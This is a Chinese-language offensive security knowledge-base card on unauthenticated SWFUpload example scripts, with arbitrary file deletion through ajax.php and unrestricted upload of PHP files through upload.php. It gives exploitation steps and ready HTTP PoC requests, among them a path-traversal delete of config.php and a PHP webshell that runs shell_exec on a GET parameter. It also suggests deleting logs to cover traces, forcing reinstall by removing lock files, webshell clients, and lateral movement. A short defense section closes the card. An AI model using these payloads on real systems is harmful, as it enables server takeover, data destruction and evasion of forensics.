---
id: web-generic-file-upload-swfupload-ajax-src-unlink-upload-php
title: swfupload 示例脚本未鉴权：ajax.php 的 src 参数任意文件删除 + upload.php 不限扩展名上传 php webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: swfupload-ajax-unlink-upload-webshell
tags:
- web
- file-upload
- php
- swfupload
- arbitrary-file-delete
- webshell
- component
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V969
  verified_at: '2026-11-20T15:23:12+08:00'
  notes: 已对照原文与图06/07/08核对：图06 swfupload/ 目录含 ajax.php/index.php/upload.php；图07 ajax.php 源码 $src=$_GET['src']; if(file_exists($src)){unlink($src);}；图08 POST /manager/swfupload/upload.php multipart name="Filename" 响应 upload/cf432790e1223c7c9c305620a87a206.php（保留 .php 扩展名），与卡内 PoC/步骤一致。upload.php 内部『随机哈希重命名保留扩展名、无白名单/内容校验』由响应文件名与上传 php 成功直接佐证，本地拉源码复现流程为原文描述。与 ZBZCMS up.php run=del、ZBZCMS 三未授权上传等卡非同链。原文未写组件版本，affected_versions 留空。未验证点：PoC 未本机复跑；frontmatter 无 sources/source_url。dup-scan 无涉及本卡 pair。
url: /docs/web/generic/file-upload/web-generic-file-upload-swfupload-ajax-src-unlink-upload-php/
draft: false
kb_aliases:
- swfupload 任意文件删除
- swfupload 任意文件上传
- upload.php 上传 php
- ajax.php src unlink
- Flash 上传组件漏洞
- 示例脚本裸奔
---

## 一句话结论

SWFUpload（老式 Flash 上传组件）常连同示例脚本 `ajax.php`、`upload.php` 一起被复制进站点目录且不做鉴权：`ajax.php` 把 `$_GET['src']` 直接交给 `file_exists`/`unlink`，删除任意服务器文件；`upload.php` 接收 multipart 的 `Filename` 字段把文件保存到 `upload/` 目录，以随机哈希命名但原样保留扩展名、无白名单与内容校验，上传 `.php` 文件后直接访问即执行，形成 webshell。

## 原理

- **任意文件删除**：示例 `ajax.php` 的逻辑是 `$src = $_GET['src']; if (file_exists($src)) { unlink($src); }`。`src` 完全由请求控制，`file_exists` 还提供文件存在性探测（路径存在返回删除成功、不存在无动作），配合相对路径（`../`）或绝对路径可删除站点配置、安装锁文件、其它用户上传内容等。
- **任意文件上传**：示例 `upload.php` 只从 multipart 取 `Filename` 字段作为保存依据，把内容写入相对 `upload/` 目录，用随机哈希重命名主文件名但保留原始扩展名，没有扩展名白名单、MIME/魔数校验；站点由 PHP 解析，`.php` 落地即在 Web 根内可执行。
- **为什么常可利用**：这些示例脚本是为演示前端 Flash 上传功能附带的分发包内容，供应商整目录复制部署到生产后往往不删除/不加固；脚本自身无会话校验，未登录即可调用。
- **本地复现工作流**：遇到未知/混淆的 `upload.php` 时，从公开代码托管平台拉取同款 swfupload 源码，放到本地 phpstudy 等环境直接上传 php 试探并抓取成功的 multipart 请求，再把该请求原样重放到目标，避免盲目猜测参数。

## 触发条件

- 目标站点存在 swfupload 示例目录（常见路径 `/manager/swfupload/`、`/swfupload/`）且目录可访问；
- `ajax.php`/`upload.php` 未被删除或加鉴权；
- Web 服务器以 PHP 解析 `upload/` 目录下的文件（默认配置）。

## 利用步骤

1. 通过目录扫描/源码泄露定位 `swfupload` 目录，确认 `ajax.php`、`upload.php` 可访问。
2. 任意文件删除：`GET /swfupload/ajax.php?src=../<目标文件>`（相对 upload 脚本所在目录）或绝对路径，利用 `file_exists` 返回差异探测文件是否存在，再删除关键文件。
3. 任意文件上传：本地拉同款源码（或直接用已知字段名 `Filename`）构造 multipart 请求上传 `1.php`，响应体返回 `upload/<hash>.php`。
4. 访问 `upload/<hash>.php` 执行命令，获得 WebShell。
5. 以 WebShell 为据点继续提权/横向。

## PoC

```http
# 任意文件删除
GET /swfupload/ajax.php?src=../config.php HTTP/1.1
Host: <target>

# 任意文件上传（字段名 Filename，原文响应回显 upload/<hash>.php）
POST /swfupload/upload.php HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----boundary

------boundary
Content-Disposition: form-data; name="Filename"; filename="1.php"
Content-Type: application/octet-stream

<?php echo shell_exec($_GET['c']); ?>
------boundary--
```

响应：`upload/cf432790e1223c7c9c305620a87a206.php`，访问 `upload/<hash>.php?c=whoami` 即执行。

## 变体与关联

- 同目录常同时部署 ueditor（历史版本有 SSRF/上传问题），可一并测试；
- 删除接口可用于删除 install 锁文件触发重装、删除日志/配置清理痕迹；
- 其它老式上传组件（swf、Flash 时代 demo）同样常带未加固示例脚本，参见文件上传层其它组件专卡；
- 上传成功后可用冰蝎/哥斯拉等客户端连接，或直接写内存马。

## 检测与防御

- 删除 Web 目录中的 swfupload 示例脚本与未使用组件，或加统一鉴权；
- 上传接口服务端强制白名单扩展名 + 随机重命名 + 图片二次渲染，上传目录禁止脚本执行；
- 对 `file_exists`/`unlink` 类接口做路径规范化与目录白名单，禁止相对/绝对路径穿越；
- 监控 Web 目录新增可执行文件及对 `ajax.php?src=` 的异常请求。
